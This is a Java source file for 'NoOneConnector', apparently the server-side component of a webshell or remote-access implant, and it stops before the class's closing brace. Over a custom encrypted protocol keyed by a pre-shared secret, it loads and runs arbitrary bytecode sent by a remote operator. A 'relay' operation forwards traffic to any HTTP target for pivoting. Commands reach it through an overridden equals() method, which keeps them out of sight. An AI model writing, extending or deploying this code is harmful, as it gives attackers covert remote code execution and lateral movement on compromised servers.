import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.lang.reflect.InvocationTargetException;
import java.net.HttpURLConnection;
import java.net.URL;
import java.security.MessageDigest;
import java.security.NoSuchAlgorithmException;
import java.security.SecureRandom;
import java.util.ArrayList;
import java.util.Hashtable;
import java.util.Iterator;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;

/**
 * Single-file Java NNEP/1.0 connector targeting JDK 1.5+ (bytecode 49.0).
 * Extends ClassLoader directly so per-plugin collectible loaders require no inner class.
 */
public final class NoOneConnector extends ClassLoader {

    private static final String CFG_PLUGIN_PUBKEY = "";

    public static final int HEADER_SIZE = 15;
    public static final int TAG_SIZE = 16;
    public static final int MIN_FRAME_SIZE = HEADER_SIZE + TAG_SIZE;
    public static final int PROTOCOL_VER = 1;
    public static final int FLAG_RESPONSE = 0x01;

    public static final int MAX_PAYLOAD_BYTES = 262144;
    public static final int MAX_CACHED_PLUGINS = 16;
    public static final int MAX_CACHE_BYTES = 2097152;
    public static final int MAX_RESULT_BYTES = 4194304;
    public static final int MAX_ERROR_DETAIL = 512;

    private final byte[] magic;
    private final byte[] encKey;
    private final byte[] macKey;
    private final SecureRandom rng;
    // Insertion-order LinkedHashMap acts as O(1) LRU cache; entry is Object[8] to avoid inner classes.
    private final LinkedHashMap<String, Object[]> pluginCache;
    private final Object cacheLock;
    private int cacheBytes;

    private Object installedCollector;

    public NoOneConnector(byte[] psk, Object collector) {
        this(psk);
        if (collector == null) {
            throw new IllegalArgumentException("missing installed collector");
        }
        this.installedCollector = collector;
    }

    public NoOneConnector(byte[] psk) {
        super();
        if (psk == null || psk.length != 32) {
            throw new IllegalArgumentException("PSK must be 32 bytes");
        }
        MessageDigest tagMd = newSha256();
        tagMd.update(rawBytes("NNEP-TAG"));
        byte[] tagHash = tagMd.digest(psk);
        this.magic = new byte[]{tagHash[0], tagHash[1]};
        this.encKey = hmacSha256(psk, rawBytes("NNEP-ENC"));
        this.macKey = hmacSha256(psk, rawBytes("NNEP-MAC"));
        this.rng = new SecureRandom();
        this.pluginCache = new LinkedHashMap<String, Object[]>();
        this.cacheLock = new Object();
        this.cacheBytes = 0;
    }

    // Spawns a disposable, GC-collectible per-plugin ClassLoader without introducing an inner class.
    private NoOneConnector(ClassLoader parent) {
        super(parent);
        this.magic = null;
        this.encKey = null;
        this.macKey = null;
        this.rng = null;
        this.pluginCache = null;
        this.cacheLock = null;
        this.cacheBytes = 0;
    }

    private Class<?> definePluginClass(byte[] bytecode) {
        return defineClass(null, bytecode, 0, bytecode.length);
    }

    // Zero-reflection host bridge via Object#equals: ctx = {byte[] wire, byte[][] outHolder, Integer optionalNowUnixSec}.
    public boolean equals(Object obj) {
        if (obj == this) {
            return true;
        }
        if (!(obj instanceof Object[])) {
            return false;
        }
        Object[] ctx = (Object[]) obj;
        if (ctx.length < 2 || !(ctx[0] instanceof byte[]) || !(ctx[1] instanceof byte[][])) {
            return false;
        }
        byte[] wire = (byte[]) ctx[0];
        byte[][] outHolder = (byte[][]) ctx[1];
        int nowSec = 0;
        if (ctx.length >= 3 && (ctx[2] instanceof Integer)) {
            nowSec = ((Integer) ctx[2]).intValue();
        }
        try {
            byte[] resp = handleInboundFrame(wire, nowSec);
            outHolder[0] = resp;
            return resp != null;
        } catch (Throwable t) {
            outHolder[0] = null;
            return false;
        }
    }

    public byte[] handleInboundFrame(byte[] wire, int nowUnixSec) {
        if (wire == null || wire.length < MIN_FRAME_SIZE
                || wire[0] != magic[0] || wire[1] != magic[1]) {
            return null;
        }
        int ver = (wire[2] >>> 4) & 0x0f;
        int flags = wire[2] & 0x0f;
        if (ver != PROTOCOL_VER || (flags & FLAG_RESPONSE) != 0) {
            return null;
        }

        int reqTs = readBE32(wire, 3);
        if (nowUnixSec != 0) {
            long diff = (nowUnixSec & 0xffffffffL) - (reqTs & 0xffffffffL);
            if (diff < 0L) {
                diff = -diff;
            }
            if (diff > 300L) {
                return null;
            }
        }

        int ctEnd = wire.length - TAG_SIZE;
        byte[] wantTag = hmacSha256(macKey, wire, 0, ctEnd);
        int tagDiff = 0;
        for (int i = 0; i < TAG_SIZE; i++) {
            tagDiff |= (wire[ctEnd + i] ^ wantTag[i]) & 0xff;
        }
        if (tagDiff != 0) {
            return null;
        }

        byte[] reqNonce = new byte[12];
        System.arraycopy(wire, 3, reqNonce, 0, 12);
        byte[] plain = chacha20Xor(encKey, 1, reqNonce, wire, HEADER_SIZE, ctEnd - HEADER_SIZE);

        Hashtable<String, byte[]> req = decodeKV(plain);
        if (req == null) {
            return null;
        }

        Hashtable<String, byte[]> resp;
        try {
            resp = dispatch(req);
        } catch (Throwable t) {
            resp = errorResp(
                    runtimeLabel(),
                    "exec_failed",
                    installedCollector == null ? describeThrowable(t) : null
            );
        }

        byte[] respPlain = encodeKV(resp);
        int respTs = (nowUnixSec != 0) ? nowUnixSec : reqTs;
        byte[] respNonce = new byte[12];
        writeBE32(respNonce, 0, respTs);
        byte[] rnd = new byte[8];
        rng.nextBytes(rnd);
        System.arraycopy(rnd, 0, respNonce, 4, 8);

        byte[] respCt = chacha20Xor(encKey, 1, respNonce, respPlain, 0, respPlain.length);
        byte[] out = new byte[HEADER_SIZE + respCt.length + TAG_SIZE];
        out[0] = magic[0];
        out[1] = magic[1];
        out[2] = (byte) ((PROTOCOL_VER << 4) | FLAG_RESPONSE);
        System.arraycopy(respNonce, 0, out, 3, 12);
        System.arraycopy(respCt, 0, out, HEADER_SIZE, respCt.length);

        byte[] respTag = hmacSha256(macKey, out, 0, HEADER_SIZE + respCt.length);
        System.arraycopy(respTag, 0, out, HEADER_SIZE + respCt.length, TAG_SIZE);
        return out;
    }

    private static String runtimeLabel() {
        return "java " + System.getProperty("java.version", "1.5");
    }

    private Hashtable<String, byte[]> dispatch(Hashtable<String, byte[]> req) {
        Hashtable<String, byte[]> resp = new Hashtable<String, byte[]>();
        String op = getStr(req, "op");
        String runtime = runtimeLabel();

        if ("ping".equals(op)) {
            resp.put("status", rawBytes("ok"));
            resp.put("pong", rawBytes("1"));
            resp.put("runtime", rawBytes(runtime));
            return resp;
        }
        if ("echo".equals(op)) {
            resp.put("status", rawBytes("ok"));
            resp.put("runtime", rawBytes(runtime));
            byte[] data = req.get("data");
            if (data != null) {
                resp.put("data", data);
            }
            return resp;
        }
        if (installedCollector != null) {
            if (!"plugin_exec".equals(op) || !"diag.sys_info".equals(getStr(req, "plugin_id"))
                    || !"1.0.0".equals(getStr(req, "plugin_ver")) || req.size() != (req.containsKey("args") ? 4 : 3)) {
                return errorResp(runtime, "operation_denied", null);
            }
            Hashtable<String, byte[]> args = req.containsKey("args")
                    ? decodeKV(req.get("args"))
                    : new Hashtable<String, byte[]>();
            if (args == null) {
                return errorResp(runtime, "invalid_payload", null);
            }
            Hashtable<String, byte[]> out = new Hashtable<String, byte[]>();
            long start = System.currentTimeMillis();
            if (!installedCollector.equals(new Object[]{"exec", args, out})) {
                return errorResp(runtime, "exec_failed", null);
            }
            byte[] result = encodeKV(out);
            if (result.length > MAX_RESULT_BYTES) {
                return errorResp(runtime, "result_too_large", null);
            }
            resp.put("result", result);
            resp.put("status", rawBytes("ok"));
            resp.put("duration_ms", rawBytes(Long.toString(System.currentTimeMillis() - start)));
            resp.put("cache_hit", rawBytes("0"));
            resp.put("plugin_id", req.get("plugin_id"));
            resp.put("plugin_ver", req.get("plugin_ver"));
            resp.put("runtime", rawBytes(runtime));
            return resp;
        }
        if ("relay".equals(op)) {
            return handleRelay(req, runtime);
        }
        if ("plugin_load".equals(op)) {
            return handlePluginLoad(req, runtime);
        }
        if ("plugin_exec".equals(op)) {
            return handlePluginExec(req, runtime);
        }
        if ("plugin_list".equals(op)) {
            return handlePluginList(runtime);
        }
        if ("plugin_unload".equals(op)) {
            return handlePluginUnload(req, runtime);
        }
        return errorResp(runtime, "unknown_op", null);
    }

    private Hashtable<String, byte[]> handleRelay(Hashtable<String, byte[]> req, String runtime) {
        byte[] inner = req.get("frame");
        int len = (inner != null) ? inner.length : 0;
        String target = getStr(req, "target");
        if (target.length() == 0) {
            Hashtable<String, byte[]> resp = new Hashtable<String, byte[]>();
            resp.put("status", rawBytes("ok"));
            resp.put("forwarded_bytes", rawBytes(Integer.toString(len)));
            return resp;
        }
        if (!target.startsWith("http://") && !target.startsWith("https://")) {
            return errorResp(runtime, "invalid_target", "target must start with http:// or https://");
        }
        int timeoutMs = 5000;
        String tStr = getStr(req, "timeout_ms");
        if (tStr.length() > 0) {
            try {
                int parsed = Integer.parseInt(tStr);
                if (parsed >= 500 && parsed <= 30000) {
                    timeoutMs = parsed;
                }
            } catch (Throwable ignored) {
            }
        }
        HttpURLConnection conn = null;
        try {
            conn = (HttpURLConnection) new URL(target).openConnection();
            conn.setRequestMethod("POST");
            conn.setDoOutput(true);
            conn.setDoInput(true);
            conn.setUseCaches(false);
            conn.setRequestProperty("Content-Type", "application/octet-stream");
            conn.setConnectTimeout(timeoutMs);
            conn.setReadTimeout(timeoutMs);

            OutputStream os = conn.getOutputStream();
            try {
                if (inner != null && len > 0) {
                    os.write(inner);
                }
                os.flush();
            } finally {
                os.close();
            }

            int code = conn.getResponseCode();
            InputStream is = (code >= 400) ? conn.getErrorStream() : conn.getInputStream();
            ByteArrayOutputStream bos = new ByteArrayOutputStream();
            if (is != null) {
                try {
                    byte[] buf = new byte[4096];
                    int n;
                    int total = 0;
                    while ((n = is.read(buf)) != -1) {
                        total += n;
                        if (total > MAX_RESULT_BYTES) {
                            return errorResp(runtime, "result_too_large", "relay response exceeds limit");
                        }
                        bos.write(buf, 0, n);
                    }
                } finally {
                    is.close();
                }
            }
            Hashtable<String, byte[]> resp = new Hashtable<String, byte[]>();
            resp.put("status", rawBytes("ok"));
            resp.put("forwarded_bytes", rawBytes(Integer.toString(len)));
            resp.put("http_status", rawBytes(Integer.toString(code)));
            resp.put("frame", bos.toByteArray());
            return resp;
        } catch (Throwable t) {
            return errorResp(runtime, "relay_failed", describeThrowable(t));
        } finally {
            if (conn != null) {
                try {
                    conn.disconnect();
                } catch (Throwable ignored) {
                }
            }
        }
    }

    private Hashtable<String, byte[]> handlePluginLoad(Hashtable<String, byte[]> req, String runtime) {
        String id = getStr(req, "plugin_id");
        if (!isValidPluginId(id)) {
            return errorResp(runtime, "invalid_plugin_id", "plugin_id must match [A-Za-z0-9._-]{1,64}");
        }
        String ver = getStr(req, "plugin_ver");
        if (!isValidPluginVer(ver)) {
            return errorResp(runtime, "invalid_plugin_ver", "plugin_ver must match [A-Za-z0-9._+-]{1,32}");
        }
        byte[] payload = req.get("payload");
        if (payload == null || payload.length == 0) {
            return errorResp(runtime, "invalid_payload", "missing payload");
        }
        if (payload.length > MAX_PAYLOAD_BYTES) {
            return errorResp(runtime, "payload_too_large", "payload exceeds " + MAX_PAYLOAD_BYTES + " bytes");
        }
        if (CFG_PLUGIN_PUBKEY.length() > 0 && req.get("sig") == null) {
            return errorResp(runtime, "sig_required", "plugin signature required");
        }
        byte[] actualSha = sha256(payload);
        byte[] expectSha = req.get("sha256");
        if (expectSha != null) {
            if (expectSha.length != 32) {
                return errorResp(runtime, "invalid_payload", "sha256 must be 32 bytes");
            }
            if (!constantTimeEquals(actualSha, expectSha)) {
                return errorResp(runtime, "digest_mismatch", "payload sha256 mismatch");
            }
        }

        synchronized (cacheLock) {
            Object[] existing = pluginCache.get(id);
            if (existing != null && ver.equals(existing[1]) && constantTimeEquals((byte[]) existing[2], actualSha)) {
                touchLruLocked(id);
                Hashtable<String, byte[]> resp = new Hashtable<String, byte[]>();
                resp.put("status", rawBytes("ok"));
                resp.put("runtime", rawBytes(runtime));
                resp.put("plugin_id", rawBytes(id));
                resp.put("plugin_ver", rawBytes(ver));
                resp.put("already_loaded", rawBytes("1"));
                return resp;
            }
        }

        Object[] loaded;
        try {
            loaded = instantiatePlugin(id, ver, actualSha, payload);
        } catch (Throwable t) {
            return errorResp(runtime, "load_failed", describeThrowable(t));
        }

        List<String> evicted = new ArrayList<String>();
        List<Object> toClose = new ArrayList<Object>();
        synchronized (cacheLock) {
            putCacheEntryLocked(id, loaded, evicted, toClose);
        }
        closePluginInstances(toClose);

        Hashtable<String, byte[]> resp = new Hashtable<String, byte[]>();
        resp.put("status", rawBytes("ok"));
        resp.put("runtime", rawBytes(runtime));
        resp.put("plugin_id", rawBytes(id));
        resp.put("plugin_ver", rawBytes(ver));
        resp.put("already_loaded", rawBytes("0"));
        if (!evicted.isEmpty()) {
            resp.put("evicted", rawBytes(joinStrings(evicted, ",")));
        }
        return resp;
    }

    private Hashtable<String, byte[]> handlePluginExec(Hashtable<String, byte[]> req, String runtime) {
        String id = getStr(req, "plugin_id");
        String ver = getStr(req, "plugin_ver");
        byte[] payload = req.get("payload");
        boolean wantCache = "1".equals(getStr(req, "cache"));

        Hashtable<String, byte[]> args = new Hashtable<String, byte[]>();
        byte[] rawArgs = req.get("args");
        if (rawArgs != null && rawArgs.length > 0) {
            args = decodeKV(rawArgs);
            if (args == null) {
                return errorResp(runtime, "invalid_payload", "malformed args KV");
            }
        }

        Object[] entry = null;
        boolean cacheHit = false;
        boolean ephemeral = false;

        if (payload != null && payload.length > 0) {
            if (payload.length > MAX_PAYLOAD_BYTES) {
                return errorResp(runtime, "payload_too_large", "payload exceeds " + MAX_PAYLOAD_BYTES + " bytes");
            }
            if (CFG_PLUGIN_PUBKEY.length() > 0 && req.get("sig") == null) {
                return errorResp(runtime, "sig_required", "plugin signature required");
            }
            if (wantCache) {
                if (!isValidPluginId(id)) {
                    return errorResp(runtime, "invalid_plugin_id", "plugin_id required when cache=1");
                }
                if (!isValidPluginVer(ver)) {
                    return errorResp(runtime, "invalid_plugin_ver", "plugin_ver required when cache=1");
                }
            } else if (id.length() > 0 && !isValidPluginId(id)) {
                return errorResp(runtime, "invalid_plugin_id", "invalid plugin_id");
            }

            byte[] actualSha = sha256(payload);
            byte[] expectSha = req.get("sha256");
            if (expectSha != null) {
                if (expectSha.length != 32) {
                    return errorResp(runtime, "invalid_payload", "sha256 must be 32 bytes");
                }
                if (!constantTimeEquals(actualSha, expectSha)) {
                    return errorResp(runtime, "digest_mismatch", "payload sha256 mismatch");
                }
            }

            if (wantCache) {
                synchronized (cacheLock) {
                    Object[] existing = pluginCache.get(id);
                    if (existing != null && ver.equals(existing[1]) && constantTimeEquals((byte[]) existing[2], actualSha)) {
                        touchLruLocked(id);
                        entry = existing;
                        cacheHit = true;
                    }
                }
                if (entry == null) {
                    try {
                        entry = instantiatePlugin(id, ver, actualSha, payload);
                    } catch (Throwable t) {
                        return errorResp(runtime, "load_failed", describeThrowable(t));
                    }
                    List<String> evicted = new ArrayList<String>();
                    List<Object> toClose = new ArrayList<Object>();
                    synchronized (cacheLock) {
                        putCacheEntryLocked(id, entry, evicted, toClose);
                    }
                    closePluginInstances(toClose);
                }
            } else {
                try {
                    entry = instantiatePlugin(id, ver, actualSha, payload);
                } catch (Throwable t) {
                    return errorResp(runtime, "load_failed", describeThrowable(t));
                }
                ephemeral = true;
            }
        } else {
            if (!isValidPluginId(id)) {
                return errorResp(runtime, "invalid_plugin_id", "plugin_id required when payload is absent");
            }
            synchronized (cacheLock) {
                entry = pluginCache.get(id);
                if (entry == null) {
                    return errorResp(runtime, "plugin_not_found", "plugin not cached: " + id);
                }
                if (ver.length() > 0 && !ver.equals(entry[1])) {
                    return errorResp(runtime, "plugin_version_mismatch",
                            "cached=" + entry[1] + " requested=" + ver);
                }
                touchLruLocked(id);
                ((int[]) entry[6])[0]++;
            }
            cacheHit = true;
        }

        if (cacheHit && payload != null && payload.length > 0) {
            synchronized (cacheLock) {
                ((int[]) entry[6])[0]++;
            }
        }

        Object pluginInstance = entry[3];
        String resolvedId = (String) entry[0];
        String resolvedVer = (String) entry[1];
        // Plugins check (ctx[2] instanceof Hashtable), so keep Hashtable across the plugin ABI boundary.
        Hashtable<Object, Object> outMap = new Hashtable<Object, Object>();
        long t0 = System.currentTimeMillis();
        boolean ok;
        try {
            ok = pluginInstance.equals(new Object[]{"exec", args, outMap});
        } catch (Throwable t) {
            return errorResp(runtime, "exec_failed", describeThrowable(t));
        } finally {
            if (ephemeral) {
                closeSingle(pluginInstance);
            }
        }
        long durMs = System.currentTimeMillis() - t0;

        if (!ok) {
            return errorResp(runtime, "abi_mismatch", "plugin equals(exec) returned false");
        }

        Hashtable<String, byte[]> normOut = new Hashtable<String, byte[]>();
        for (Map.Entry<Object, Object> item : outMap.entrySet()) {
            Object ko = item.getKey();
            if (!(ko instanceof String)) {
                return errorResp(runtime, "abi_mismatch", "non-string result key");
            }
            String ks = (String) ko;
            Object vo = item.getValue();
            byte[] vb;
            if (vo instanceof byte[]) {
                vb = (byte[]) vo;
            } else if (vo instanceof String) {
                vb = utf8Bytes((String) vo);
            } else if (vo == null) {
                vb = new byte[0];
            } else {
                vb = utf8Bytes(vo.toString());
            }
            normOut.put(ks, vb);
        }

        byte[] encodedResult = encodeKV(normOut);
        if (encodedResult.length > MAX_RESULT_BYTES) {
            return errorResp(runtime, "result_too_large", "result exceeds " + MAX_RESULT_BYTES + " bytes");
        }

        Hashtable<String, byte[]> resp = new Hashtable<String, byte[]>();
        resp.put("status", rawBytes("ok"));
        resp.put("runtime", rawBytes(runtime));
        if (resolvedId != null && resolvedId.length() > 0) {
            resp.put("plugin_id", rawBytes(resolvedId));
        }
        if (resolvedVer != null && resolvedVer.length() > 0) {
            resp.put("plugin_ver", rawBytes(resolvedVer));
        }
        resp.put("cache_hit", rawBytes(cacheHit ? "1" : "0"));
        resp.put("duration_ms", rawBytes(Long.toString(durMs)));
        resp.put("result", encodedResult);
        return resp;
    }

    private Hashtable<String, byte[]> handlePluginList(String runtime) {
        StringBuilder tsv = new StringBuilder();
        int count;
        int totalBytes;
        synchronized (cacheLock) {
            count = pluginCache.size();
            totalBytes = cacheBytes;
            List<Object[]> entries = new ArrayList<Object[]>(pluginCache.values());
            for (int i = entries.size() - 1; i >= 0; i--) {
                Object[] e = entries.get(i);
                if (tsv.length() > 0) {
                    tsv.append('\n');
                }
                tsv.append((String) e[0]).append('\t')
                        .append((String) e[1]).append('\t')
                        .append(((Integer) e[5]).intValue()).append('\t')
                        .append(((int[]) e[6])[0]).append('\t')
                        .append(hexEncode((byte[]) e[2]));
            }
        }
        Hashtable<String, byte[]> resp = new Hashtable<String, byte[]>();
        resp.put("status", rawBytes("ok"));
        resp.put("runtime", rawBytes(runtime));
        resp.put("cache_mode", rawBytes("collectible_loader"));
        resp.put("cache_count", rawBytes(Integer.toString(count)));
        resp.put("cache_cap", rawBytes(Integer.toString(MAX_CACHED_PLUGINS)));
        resp.put("cache_bytes", rawBytes(Integer.toString(totalBytes)));
        resp.put("cache_max_bytes", rawBytes(Integer.toString(MAX_CACHE_BYTES)));
        resp.put("max_payload_bytes", rawBytes(Integer.toString(MAX_PAYLOAD_BYTES)));
        resp.put("plugins", rawBytes(tsv.toString()));
        return resp;
    }

    private Hashtable<String, byte[]> handlePluginUnload(Hashtable<String, byte[]> req, String runtime) {
        String id = getStr(req, "plugin_id");
        if (!"*".equals(id) && !isValidPluginId(id)) {
            return errorResp(runtime, "invalid_plugin_id", "plugin_id must be valid id or *");
        }
        List<Object> toClose = new ArrayList<Object>();
        int unloaded = 0;
        synchronized (cacheLock) {
            if ("*".equals(id)) {
                unloaded = pluginCache.size();
                for (Object[] e : pluginCache.values()) {
                    toClose.add(e[3]);
                }
                pluginCache.clear();
                cacheBytes = 0;
            } else {
                Object[] e = pluginCache.remove(id);
                if (e != null) {
                    cacheBytes -= ((Integer) e[5]).intValue();
                    if (cacheBytes < 0) {
                        cacheBytes = 0;
                    }
                    toClose.add(e[3]);
                    unloaded = 1;
                }
            }
        }
        closePluginInstances(toClose);

        Hashtable<String, byte[]> resp = new Hashtable<String, byte[]>();
        resp.put("status", rawBytes("ok"));
        resp.put("runtime", rawBytes(runtime));
        resp.put("unloaded", rawBytes(Integer.toString(unloaded)));
        return resp;
    }

    private Object[] instantiatePlugin(String id, String ver, byte[] sha, byte[] bytecode) throws Exception {
        ClassLoader parent = null;
        try {
            parent = Thread.currentThread().getContextClassLoader();
        } catch (Throwable ignored) {
        }
        if (parent == null) {
            parent = this.getClass().getClassLoader();
        }
        NoOneConnector childLoader = new NoOneConnector(parent);
        Class<?> cls = childLoader.definePluginClass(bytecode);
        Object instance;
        try {
            instance = cls.getConstructor().newInstance();
        } catch (InvocationTargetException ite) {
            Throwable target = ite.getTargetException();
            if (target instanceof Exception) {
                throw (Exception) target;
            }
            throw new RuntimeException(String.valueOf(target));
        }
        return new Object[]{
            id, ver, sha, instance, childLoader,
            Integer.valueOf(bytecode.length), new int[]{0}, Long.valueOf(System.currentTimeMillis())
        };
    }

    private void putCacheEntryLocked(String id, Object[] entry, List<String> evicted, List<Object> toClose) {
        int newSize = ((Integer) entry[5]).intValue();
        Object[] old = pluginCache.remove(id);
        if (old != null) {
            cacheBytes -= ((Integer) old[5]).intValue();
            if (cacheBytes < 0) {
                cacheBytes = 0;
            }
            toClose.add(old[3]);
        }
        while (!pluginCache.isEmpty()
                && (pluginCache.size() >= MAX_CACHED_PLUGINS || cacheBytes + newSize > MAX_CACHE_BYTES)) {
            Iterator<Map.Entry<String, Object[]>> it = pluginCache.entrySet().iterator();
            Map.Entry<String, Object[]> oldest = it.next();
            it.remove();
            Object[] ev = oldest.getValue();
            cacheBytes -= ((Integer) ev[5]).intValue();
            if (cacheBytes < 0) {
                cacheBytes = 0;
            }
            evicted.add(oldest.getKey());
            toClose.add(ev[3]);
        }
        pluginCache.put(id, entry);
        cacheBytes += newSize;
    }

    private void touchLruLocked(String id) {
        Object[] existing = pluginCache.remove(id);
        if (existing != null) {
            pluginCache.put(id, existing);
        }
    }

    private static void closePluginInstances(List<Object> instances) {
        for (Object instance : instances) {
            closeSingle(instance);
        }
    }

    private static void closeSingle(Object pluginInstance) {
        if (pluginInstance == null) {
            return;
        }
        try {
            pluginInstance.equals(new Object[]{"close"});
        } catch (Throwable ignored) {
        }
    }

    private static Hashtable<String, byte[]> errorResp(String runtime, String code, String detail) {
        Hashtable<String, byte[]> resp = new Hashtable<String, byte[]>();
        resp.put("status", rawBytes("error"));
        resp.put("error", rawBytes(code));
        resp.put("runtime", rawBytes(runtime));
        if (detail != null && detail.length() > 0) {
            byte[] db = utf8Bytes(detail);
            if (db.length > MAX_ERROR_DETAIL) {
                byte[] cut = new byte[MAX_ERROR_DETAIL];
                System.arraycopy(db, 0, cut, 0, MAX_ERROR_DETAIL);
                db = cut;
            }
            resp.put("error_detail", db);
        }
        return resp;
    }

    private static String describeThrowable(Throwable t) {
        if (t == null) {
            return "unknown error";
        }
        String msg = t.getMessage();
        String cls = t.getClass().getName();
        return (msg != null && msg.length() > 0) ? (cls + ": " + msg) : cls;
    }

    private static boolean isValidPluginId(String s) {
        if (s == null || s.length() < 1 || s.length() > 64) {
            return false;
        }
        for (int i = 0; i < s.length(); i++) {
            char c = s.charAt(i);
            boolean ok = (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z')
                    || (c >= '0' && c <= '9') || c == '.' || c == '_' || c == '-';
            if (!ok) {
                return false;
            }
        }
        return true;
    }

    private static boolean isValidPluginVer(String s) {
        if (s == null || s.length() < 1 || s.length() > 32) {
            return false;
        }
        for (int i = 0; i < s.length(); i++) {
            char c = s.charAt(i);
            boolean ok = (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z')
                    || (c >= '0' && c <= '9') || c == '.' || c == '_' || c == '+' || c == '-';
            if (!ok) {
                return false;
            }
        }
        return true;
    }

    private static String joinStrings(List<String> items, String sep) {
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < items.size(); i++) {
            if (i > 0) {
                sb.append(sep);
            }
            sb.append(items.get(i));
        }
        return sb.toString();
    }

    private static String getStr(Hashtable<String, byte[]> map, String key) {
        byte[] b = map.get(key);
        return (b != null) ? utf8String(b) : "";
    }

    // MessageDigest.isEqual was not constant-time before JDK 6u17.
    private static boolean constantTimeEquals(byte[] a, byte[] b) {
        if (a == null || b == null || a.length != b.length) {
            return false;
        }
        int diff = 0;
        for (int i = 0; i < a.length; i++) {
            diff |= (a[i] ^ b[i]) & 0xff;
        }
        return diff == 0;
    }

    public static byte[] encodeKV(Hashtable<String, byte[]> map) {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        for (Map.Entry<String, byte[]> entry : map.entrySet()) {
            byte[] k = utf8Bytes(entry.getKey());
            byte[] v = entry.getValue();
            if (v == null) {
                v = new byte[0];
            }
            out.write((k.length >>> 8) & 0xff);
            out.write(k.length & 0xff);
            out.write(k, 0, k.length);
            out.write((v.length >>> 24) & 0xff);
            out.write((v.length >>> 16) & 0xff);
            out.write((v.length >>> 8) & 0xff);
            out.write(v.length & 0xff);
            out.write(v, 0, v.length);
        }
        return out.toByteArray();
    }

    public static Hashtable<String, byte[]> decodeKV(byte[] data) {
        Hashtable<String, byte[]> map = new Hashtable<String, byte[]>();
        int off = 0;
        int len = data.length;
        while (off < len) {
            if (len - off < 2) {
                return null;
            }
            int kLen = ((data[off] & 0xff) << 8) | (data[off + 1] & 0xff);
            off += 2;
            if (len - off < kLen + 4) {
                return null;
            }
            byte[] kb = new byte[kLen];
            System.arraycopy(data, off, kb, 0, kLen);
            String key = utf8String(kb);
            off += kLen;
            int vLen = readBE32(data, off);
            off += 4;
            if (vLen < 0 || vLen > len - off) {
                return null;
            }
            byte[] val = new byte[vLen];
            System.arraycopy(data, off, val, 0, vLen);
            off += vLen;
            map.put(key, val);
        }
        return map;
    }

    private static MessageDigest newSha256() {
        try {
            return MessageDigest.getInstance("SHA-256");
        } catch (NoSuchAlgorithmException e) {
            throw new IllegalStateException(e);
        }
    }

    public static byte[] sha256(byte[] msg) {
        return newSha256().digest(msg);
    }

    public static byte[] hmacSha256(byte[] key, byte[] data) {
        return hmacSha256(key, data, 0, data.length);
    }

    // Implemented over SHA-256 MessageDigest to avoid JCE provider availability gaps on minimal JDK 5+ runtimes.
    private static byte[] hmacSha256(byte[] key, byte[] data, int off, int len) {
        byte[] k = key.length > 64 ? sha256(key) : key;
        byte[] iPad = new byte[64];
        byte[] oPad = new byte[64];
        for (int i = 0; i < 64; i++) {
            int kb = (i < k.length) ? (k[i] & 0xff) : 0;
            iPad[i] = (byte) (kb ^ 0x36);
            oPad[i] = (byte) (kb ^ 0x5c);
        }
        MessageDigest md = newSha256();
        md.update(iPad);
        md.update(data, off, len);
        byte[] innerHash = md.digest();
        md.reset();
        md.update(oPad);
        return md.digest(innerHash);
    }

    public static byte[] chacha20Xor(byte[] key, int counter, byte[] nonce, byte[] src) {
        return chacha20Xor(key, counter, nonce, src, 0, src.length);
    }

    private static byte[] chacha20Xor(byte[] key, int counter, byte[] nonce, byte[] src, int srcOff, int srcLen) {
        byte[] dst = new byte[srcLen];
        int[] s = new int[16];
        int[] w = new int[16];
        s[0] = 0x61707865; s[1] = 0x3320646e; s[2] = 0x79622d32; s[3] = 0x6b206574;
        for (int i = 0; i < 8; i++) {
            s[4 + i] = readLE32(key, i * 4);
        }
        s[13] = readLE32(nonce, 0);
        s[14] = readLE32(nonce, 4);
        s[15] = readLE32(nonce, 8);

        byte[] block = new byte[64];
        for (int off = 0; off < srcLen; off += 64) {
            s[12] = counter++;
            System.arraycopy(s, 0, w, 0, 16);
            for (int r = 0; r < 10; r++) {
                qr(w, 0, 4, 8, 12);  qr(w, 1, 5, 9, 13);
                qr(w, 2, 6, 10, 14); qr(w, 3, 7, 11, 15);
                qr(w, 0, 5, 10, 15); qr(w, 1, 6, 11, 12);
                qr(w, 2, 7, 8, 13);  qr(w, 3, 4, 9, 14);
            }
            for (int i = 0; i < 16; i++) {
                writeLE32(block, i * 4, w[i] + s[i]);
            }
            int n = Math.min(64, srcLen - off);
            for (int i = 0; i < n; i++) {
                dst[off + i] = (byte) (src[srcOff + off + i] ^ block[i]);
            }
        }
        return dst;
    }

    private static void qr(int[] w, int a, int b, int c, int d) {
        w[a] += w[b]; w[d] = Integer.rotateLeft(w[d] ^ w[a], 16);
        w[c] += w[d]; w[b] = Integer.rotateLeft(w[b] ^ w[c], 12);
        w[a] += w[b]; w[d] = Integer.rotateLeft(w[d] ^ w[a], 8);
        w[c] += w[d]; w[b] = Integer.rotateLeft(w[b] ^ w[c], 7);
    }

    private static int readBE32(byte[] b, int off) {
        return ((b[off] & 0xff) << 24) | ((b[off + 1] & 0xff) << 16)
                | ((b[off + 2] & 0xff) << 8) | (b[off + 3] & 0xff);
    }

    private static void writeBE32(byte[] b, int off, int v) {
        b[off] = (byte) (v >>> 24);     b[off + 1] = (byte) (v >>> 16);
        b[off + 2] = (byte) (v >>> 8);  b[off + 3] = (byte) v;
    }

    private static int readLE32(byte[] b, int off) {
        return (b[off] & 0xff) | ((b[off + 1] & 0xff) << 8)
                | ((b[off + 2] & 0xff) << 16) | ((b[off + 3] & 0xff) << 24);
    }

    private static void writeLE32(byte[] b, int off, int v) {
        b[off] = (byte) v;              b[off + 1] = (byte) (v >>> 8);
        b[off + 2] = (byte) (v >>> 16); b[off + 3] = (byte) (v >>> 24);
    }

    private static byte[] rawBytes(String s) {
        int n = s.length();
        byte[] out = new byte[n];
        for (int i = 0; i < n; i++) {
            out[i] = (byte) s.charAt(i);
        }
        return out;
    }

    private static byte[] utf8Bytes(String s) {
        try {
            return s.getBytes("UTF-8");
        } catch (Throwable t) {
            return rawBytes(s);
        }
    }

    private static String utf8String(byte[] b) {
        try {
            return new String(b, "UTF-8");
        } catch (Throwable t) {
            char[] c = new char[b.length];
            for (int i = 0; i < b.length; i++) {
                c[i] = (char) (b[i] & 0xff);
            }
            return new String(c);
        }
    }

